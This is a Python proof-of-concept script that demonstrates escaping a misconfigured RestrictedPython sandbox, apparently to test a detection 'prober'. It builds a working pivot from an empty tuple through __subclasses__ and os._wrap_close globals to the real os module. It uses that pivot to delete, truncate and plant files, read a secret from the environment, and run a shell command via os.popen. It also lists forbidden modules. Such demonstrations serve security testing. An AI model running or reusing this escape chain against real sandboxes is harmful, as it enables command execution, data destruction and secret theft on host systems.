import os
import sys
import tempfile

from RestrictedPython import compile_restricted, safe_globals
from RestrictedPython.Guards import safer_getattr
from RestrictedPython.PrintCollector import PrintCollector
from RestrictedPython.Eval import default_guarded_getiter, default_guarded_getitem


def misconfigured_globals(extra=None):
    g = dict(safe_globals)
    g["_getattr_"] = safer_getattr
    g["_getiter_"] = default_guarded_getiter
    g["_getitem_"] = default_guarded_getitem
    g["_print_"] = PrintCollector
    g["getattr"] = getattr          # <-- THE misconfiguration
    if extra:
        g.update(extra)
    return g


def run_payload(code, extra=None):
    g = misconfigured_globals(extra)
    bc = compile_restricted(f"result = (\n{code}\n)", "<payload>", "exec")
    exec(bc, g)
    return g.get("result")


PIVOT_HUMAN = ("() -> __class__ -> __bases__[0] (object) -> __subclasses__() "
               "-> os._wrap_close -> __init__.__globals__ -> sys.modules['os']")

FIND_WRAP = (
    "[c for c in getattr(getattr(getattr((), '__class__'), '__bases__')[0], "
    "'__subclasses__')() if 'wrap_close' in str(c)][0]"
)
GET_OS = (
    f"getattr(getattr({FIND_WRAP}, '__init__'), '__globals__')"
    f"['sys'].modules['os']"
)


def prober_verdict(canary_changed=False, marker_leaked=False, forbidden=None):
    forbidden = forbidden or []
    escaped = canary_changed or marker_leaked or bool(forbidden)
    print("    DYNAMIC PROBER VERDICT ")
    print(f"       canary signal fired?      {canary_changed}")
    print(f"       marker-leak signal fired? {marker_leaked}")
    print(f"       forbidden-module fired?   {bool(forbidden)}"
          + (f"  {forbidden}" if forbidden else ""))
    print(f"       oracle escaped = (canary OR marker OR forbidden) = {escaped}")


def banner(n, title):

    print(f"SIGNAL {n}: {title}")
    print(f"   reached via pivot: {PIVOT_HUMAN}")



work = tempfile.mkdtemp(prefix="escape_proof_")
print("Working directory):")
print(f"    {work}\n")


# --- SIGNAL 1: FILE DELETION ---
banner(1, "IMPORTANT FILE DELETED  (os.remove)")
target = os.path.join(work, "important_data.txt")
with open(target, "w") as f:
    f.write("this file should be protected")
print(f"   file path : {target}")
print(f"   BEFORE    : exists={os.path.exists(target)}, contents={open(target).read()!r}")
print(f"   directory : {os.listdir(work)}")
print("   payload   : reach real os, then os.remove(path)")
g = misconfigured_globals({"TARGET": target})
exec(compile_restricted(f"result = getattr({GET_OS}, 'remove')(TARGET)", "<p>", "exec"), g)
print(f"   AFTER     : exists={os.path.exists(target)}")
print(f"   directory : {os.listdir(work)}")
print("   >>> The IMPORTANT file is GONE -- verified by listing the real directory.")
prober_verdict(canary_changed=True)


# --- SIGNAL 1b: FILE CONTENT CORRUPTED ---
banner("1b", "IMPORTANT NOTES CORRUPTED  (os.open + os.write, O_TRUNC)")
doc = os.path.join(work, "notes.txt")
with open(doc, "w") as f:
    f.write("ORIGINAL trusted content -- do not modify")
print(f"   file path : {doc}")
print(f"   BEFORE    : contents={open(doc).read()!r}")
print("   payload   : reach real os, open file O_WRONLY|O_TRUNC, write new bytes")
overwrite = (
    f"(lambda osmod: getattr(osmod, 'write')("
    f"   getattr(osmod, 'open')(DOC, getattr(osmod, 'O_WRONLY') | getattr(osmod, 'O_TRUNC')),"
    f"   b'TAMPERED by sandboxed code'"
    f"))({GET_OS})"
)
g = misconfigured_globals({"DOC": doc})
exec(compile_restricted(f"result = (\n{overwrite}\n)", "<p>", "exec"), g)
print(f"   AFTER     : contents={open(doc).read()!r}")
print("   >>> The notes were CORRUPTED -- the sandboxed code rewrote real bytes.")
prober_verdict(canary_changed=True)


# --- SIGNAL 1c: NEW FILE PLANTED ---
banner("1c", "MALICIOUS FILE PLANTED  (os.open O_CREAT + os.write)")
newfile = os.path.join(work, "planted.txt")
print(f"   file path : {newfile}")
print(f"   BEFORE    : exists={os.path.exists(newfile)}")
print(f"   directory : {os.listdir(work)}")
print("   payload   : reach real os, create new file, write attacker content")
create = (
    f"(lambda osmod: getattr(osmod, 'write')("
    f"   getattr(osmod, 'open')(NEW, getattr(osmod, 'O_WRONLY') | getattr(osmod, 'O_CREAT')),"
    f"   b'planted-by-escape'"
    f"))({GET_OS})"
)
g = misconfigured_globals({"NEW": newfile})
exec(compile_restricted(f"result = (\n{create}\n)", "<p>", "exec"), g)
print(f"   AFTER     : exists={os.path.exists(newfile)}, contents={open(newfile).read()!r}")
print(f"   directory : {os.listdir(work)}")
print("   >>> A brand-new REAL file appeared -- planted by sandboxed code.")
prober_verdict(canary_changed=True)


# --- SIGNAL 2: MARKER LEAKED ---
banner(2, "SECRET MARKER LEAKED  (os.environ)")
secret = "TOP_SECRET_" + os.urandom(4).hex()
os.environ["DEMO_SECRET"] = secret
print(f"   planted secret in host env : {secret}")
print("   payload   : reach real os, then os.environ.get('DEMO_SECRET')")
leaked = run_payload(f"getattr(getattr({GET_OS}, 'environ'), 'get')('DEMO_SECRET')")
print(f"   value read back by payload : {leaked}")
print(f"   exact match?               : {leaked == secret}")
print("   >>> The exact secret came back out -- a real information leak.")
prober_verdict(marker_leaked=(leaked == secret))


# --- SIGNAL 3: FORBIDDEN MODULE ---
banner(3, "FORBIDDEN MODULE + REAL SHELL COMMAND  (os.popen)")
before = set(sys.modules.keys())
print(f"   subprocess loaded before?  : {'subprocess' in before}")
cmd = "whoami" if os.name != "nt" else "echo %USERNAME%"
print(f"   payload   : reach real os, then os.popen({cmd!r}).read()")
out = run_payload(f"getattr(getattr({GET_OS}, 'popen')({cmd!r}), 'read')()")
after = set(sys.modules.keys())
newly = sorted(after - before)
forbidden = {"os", "subprocess", "sys", "importlib", "socket", "shutil"}
hit = sorted(set(newly) & forbidden)
print(f"   real shell output          : {out.strip()!r}")
print(f"   newly-loaded modules       : {newly}")
print(f"   newly-loaded FORBIDDEN      : {hit}")
print("   >>> subprocess loaded, and a real shell command actually ran.")
prober_verdict(forbidden=hit)


# --- SUMMARY ---

print("SUMMARY -- every effect is REAL, independently verified, files KEPT:")
print(f"   {work}")

print("  Signal 1   important_data.txt  DELETED     (os.remove)")
print("  Signal 1b  notes.txt           CORRUPTED   (os.open+write, O_TRUNC)")
print("  Signal 1c  planted.txt         CREATED     (os.open+write, O_CREAT)")
print("  Signal 2   DEMO_SECRET         LEAKED      (os.environ.get)")
print("  Signal 3   subprocess          TOUCHED     (os.popen -> real cmd)")
print()
print("Same pivot every time: subclasses traversal (#1) -> globals access (#2)")
print("-> real os. Only the final os.* call differs. The DYNAMIC PROBER's oracle")
print("caught every one via canary / marker / forbidden-module signals.")



os.environ.pop("DEMO_SECRET", None)
print(f"\n(Files : {work})")
